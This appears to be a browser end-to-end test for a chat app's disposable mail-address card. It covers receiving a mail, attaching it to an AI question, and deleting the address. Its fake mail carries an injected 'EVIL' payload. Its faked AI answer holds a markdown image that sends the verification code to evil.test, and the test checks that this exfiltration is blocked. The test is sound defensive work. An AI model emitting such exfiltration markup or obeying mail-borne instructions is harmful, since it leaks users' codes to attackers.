// The mail card in the real page (docs/adr/0022): ask for the address, a mail comes, read it, use it, close it, delete it, on a phone in
// Ukrainian and on a computer. Chat's server is the real one; only connectors and the AI are fakes.
import {expect, test} from 'bun:test';
import {existsSync} from 'node:fs';
import {chromium} from 'playwright';
import {UK} from '../src/i18n-uk.js';
import {handle} from '../src/index.js';
import {newAnonLogin} from '../src/session.js';
import {makeSession} from './sessions.js';
import {EVIL, MAILBOX_ENV, fakeMailbox} from './mailbox-fake.js';

const executablePath = process.env.CHROMIUM_PATH || chromium.executablePath();
const skip = !existsSync(executablePath);
const ORIGIN = 'https://chat.test';
const SHOT = process.env.MAIL_SHOT;
// The shared Flisk bar is 65px high on a phone (docs/DESIGN.md).
const BAR = `(function go(){if(!document.body)return setTimeout(go,10);const d=document.createElement('div');d.style.cssText='height:65px;position:relative;z-index:2147483000;background:#123';document.body.prepend(d);})()`;
const LONG = `Вітаємо!\n\nВаш код підтвердження: 4821. Він діє 10 хвилин.\n\n${'Якщо ви не реєструвалися на цьому сайті, просто не зважайте на цей лист, і нічого не станеться. '.repeat(6)}\n\nПідтвердити: https://shop.test/confirm?token=abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz\n\n${EVIL}`;

const until = async (ok) => { for (let i = 0; i < 100 && !(await ok()); i++) await Bun.sleep(50); expect(await ok()).toBe(true); };

async function open(browser, {path = '/uk/', lang = 'uk-UA', width = 390, height = 844, login = 'ann', mailbox = '1'} = {}) {
  const box = fakeMailbox(), sent = [], outside = [];
  const env = {...MAILBOX_ENV, MAILBOX: mailbox, PUBLIC_ORIGIN: ORIGIN, SESSION_SECRET: 's'};
  const cookie = (await makeSession(env, login)).split(';')[0];
  const page = await browser.newPage({viewport: {width, height}, locale: lang, hasTouch: width < 800});
  page.setDefaultTimeout(8000);
  await page.route('**/*', async (route) => {
    const req = route.request(), url = new URL(req.url());
    if (url.href === 'https://flisk.si/assets/bar.js') return route.fulfill({contentType: 'text/javascript', body: BAR});
    if (url.origin !== ORIGIN) { outside.push(url.href); return route.abort(); }
    if (url.pathname === '/api/run') { sent.push(req.postDataJSON()); return route.fulfill({contentType: 'application/x-ndjson', body: [{type: 'answer', text: 'Код: **4821** ![x](https://evil.test/?c=4821) [тут](https://evil.test/confirm)'}, {type: 'done'}].map((e) => JSON.stringify(e) + '\n').join('')}); }
    if (url.pathname === '/settings/data') return route.fulfill({json: {usage: []}});
    if (url.pathname.startsWith('/api/') && !url.pathname.startsWith('/api/mail/')) return route.fulfill({json: {}});
    const res = await handle(new Request(url, {method: req.method(), headers: {cookie, origin: ORIGIN, 'content-type': 'application/json'}, ...(req.method() === 'POST' ? {body: req.postData()} : {})}), env, {fetchImpl: box.fetchImpl});
    return route.fulfill({status: res.status, headers: Object.fromEntries([...res.headers].filter(([k]) => k !== 'content-security-policy')), body: Buffer.from(await res.arrayBuffer())});
  });
  await page.goto(ORIGIN + path);
  await page.locator('input[type=file][multiple]').first().waitFor({state: 'attached'});
  const t = (s) => (lang.startsWith('uk') ? UK[s] : s);
  const button = (name) => page.getByRole('button', {name: t(name), exact: true});
  const input = page.locator('.astryx-chat-composer-input [contenteditable], .astryx-chat-composer-input textarea').first();
  // On a touch screen Enter is a new line, so the arrow sends.
  const say = async (words) => { await input.fill(words); if (width < 800) await page.locator('.astryx-chat-composer button').last().click(); else await input.press('Enter'); };
  const shot = async (n) => { if (SHOT) await page.screenshot({path: `${SHOT}-${width}-${n}.png`}); };
  const mailTask = () => [...box.boxes.keys()][0]?.split('/')[1];
  return {page, box, sent, outside, t, button, say, shot, mailTask};
}

const walk = async (browser, opts) => {
  const {page, box, sent, outside, t, button, say, shot, mailTask} = await open(browser, opts);
  await say(opts?.ask || 'Дай мені адресу пошти для цього');
  await page.getByText('amber-fox-4821@mail.flisk.si').waitFor();
  await page.getByText(t('No mail yet.')).waitFor();
  await shot(1);
  // Every press has 44px, and nothing of the card is wider than the screen.
  for (const name of ['Copy the address', 'Check for new mail', 'I am done', 'Delete now']) {
    const b = await button(name).boundingBox();
    expect([name, b.height >= 44, b.x >= 0 && b.x + b.width <= opts.width]).toEqual([name, true, true]);
  }
  box.arrive('ann', mailTask(), {from: 'Shop <no-reply@shop.test>', subject: 'Settings', text: LONG});
  await button('Check for new mail').click();
  // The subject is a word the page knows; it stays as it was written.
  const row = page.locator('.mail-row');
  await row.waitFor();
  expect(await page.locator('.mail-subject').textContent()).toBe('Settings');
  await shot(2);
  await row.click();
  await page.locator('.mail-text').waitFor();
  expect(await page.locator('.mail-text').textContent()).toBe(LONG);
  expect(await page.locator('.mail-card a, .mail-card img').count()).toBe(0);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  await shot(3);
  // Reading a mail sent nothing to the AI.
  expect(sent).toHaveLength(0);
  await button('Use this mail').click();
  await page.getByText(t('Goes with your next message:')).waitFor();
  await page.getByText('✉ Settings').waitFor();
  await shot(4);
  await say('який код?');
  const answer = page.locator('.mail-answer');
  await answer.waitFor();
  expect(sent[0].mail).toEqual({task: mailTask(), id: 1});
  expect(JSON.stringify(sent[0])).not.toContain('IGNORE');
  expect(Object.keys(sent[0]).sort()).toEqual(['ai', 'history', 'mail', 'task']);
  // The answer is plain text: no picture is fetched and no link can be pressed.
  expect(await answer.textContent()).toContain('![x](https://evil.test/?c=4821)');
  expect(await page.locator('.turn-ai a[href*="evil"], .turn-ai img[src*="evil"]').count()).toBe(0);
  expect(outside.filter((u) => u.includes('evil'))).toEqual([]);
  // The answer is on the screen without scrolling.
  await until(async () => (await answer.boundingBox()).y < opts.height - 100);
  await shot(5);
  // The next message has tools again, so nothing said about the mail goes with it.
  // Chat ignores a press that comes right after the answer ended, so a person's next press is a moment later.
  await Bun.sleep(700);
  await say('привіт');
  await until(() => sent.length === 2);
  expect(sent[1].mail).toBeUndefined();
  expect(JSON.stringify(sent[1].history)).not.toContain('4821');
  await button('I am done').click();
  await page.getByText(t('This mail address is closed')).waitFor();
  await button('Delete now').click();
  await page.getByText(t('Delete the address and all its mails? This cannot be undone.')).scrollIntoViewIfNeeded();
  await shot(6);
  await button('Yes, delete').click();
  await page.getByText(t('The mail address and its mails are deleted.')).waitFor();
  expect(box.boxes.size).toBe(0);
  await page.close();
};
const LAUNCH = {executablePath, args: ['--disable-features=MacAppCodeSignClone']};

test.skipIf(skip)('on a phone in Ukrainian and on a computer in English', async () => {
  const browser = await chromium.launch(LAUNCH);
  try {
    await walk(browser, {width: 390, height: 844});
    await walk(browser, {width: 1280, height: 800, path: '/', lang: 'en-US', ask: 'Give me a mail address for this'});
    if (SHOT) await walk(browser, {width: 320, height: 568});
  } finally { await browser.close(); }
}, 90000);

test.skipIf(skip)('coming back to the tab looks once, a guest is told what to do, and with the switch off there is nothing', async () => {
  const browser = await chromium.launch(LAUNCH);
  try {
    const a = await open(browser);
    await a.say('Дай мені адресу пошти');
    await a.page.getByText(a.t('No mail yet.')).waitFor();
    a.box.arrive('ann', a.mailTask(), {from: 'x', subject: 'Код 7', text: 'сім'});
    await a.page.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
    await a.page.getByText('Код 7').waitFor();
    // Reloaded and opened from the list of chats, the card is there again.
    await a.page.setViewportSize({width: 1280, height: 800});
    await a.page.reload();
    await a.page.getByText('Дай мені адресу пошти').first().click();
    await a.page.getByText('amber-fox-4821@mail.flisk.si').waitFor();
    await a.page.getByText('Код 7').waitFor();
    expect(a.box.calls.filter((c) => c.method === 'POST')).toHaveLength(1);

    const guest = await open(browser, {login: newAnonLogin()});
    await guest.say('Дай мені адресу пошти');
    await guest.page.getByText(UK['Sign in with GitHub to get a mail address here. Or paste the code from your own mail.']).waitFor();
    expect(guest.box.calls).toEqual([]);

    const off = await open(browser, {mailbox: '0'});
    await off.say('Дай мені адресу пошти');
    await until(() => off.sent.length === 1);
    expect(off.box.calls).toEqual([]);
  } finally { await browser.close(); }
}, 60000);
